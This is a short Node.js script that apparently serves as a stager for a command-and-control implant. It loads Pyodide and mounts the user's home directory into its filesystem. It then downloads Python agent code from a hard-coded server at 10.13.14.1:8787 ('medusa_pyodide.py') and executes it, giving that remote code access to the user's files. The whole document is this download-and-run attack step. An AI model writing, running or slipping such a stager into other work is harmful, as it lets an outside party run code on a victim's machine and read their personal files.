import { loadPyodide } from 'pyodide';
async function main() {
    const stagerServer = 'http://10.13.14.1:8787/medusa_pyodide.py';
    const pyodide = await loadPyodide();
    const userHome = process.env.HOME || process.env.USERPROFILE;
    if (!userHome) {
        throw new Error('Neither HOME nor USERPROFILE is set');
    }
    // add debugging output to see what the userHome variable is set to
    console.log(`userHome: ${userHome}`);
    pyodide.FS.mkdirTree('/mnt/tmp');
    console.log(`Mounting ${userHome} to /mnt/tmp`);
    pyodide.FS.mount(pyodide.FS.filesystems.NODEFS, { root: userHome }, '/mnt/tmp');
    // check if pyodide mounted the directory successfully;
    // follow_mount: false returns /mnt/tmp itself, not the root mounted on it
    const mountPoint = pyodide.FS.lookupPath('/mnt/tmp', { follow_mount: false }).node;
    if (pyodide.FS.isMountpoint(mountPoint)) {
        console.log('Mount successful');
    } else {
        console.error('Mount failed');
    }
    const response = await fetch(stagerServer);
    if (!response.ok) {
        throw new Error(`Stager returned HTTP ${response.status}`);
    }
    const agentCode = await response.text();
    await pyodide.runPythonAsync(agentCode);
}
main().catch((err) => {
    console.error(err);
    process.exit(1);
});
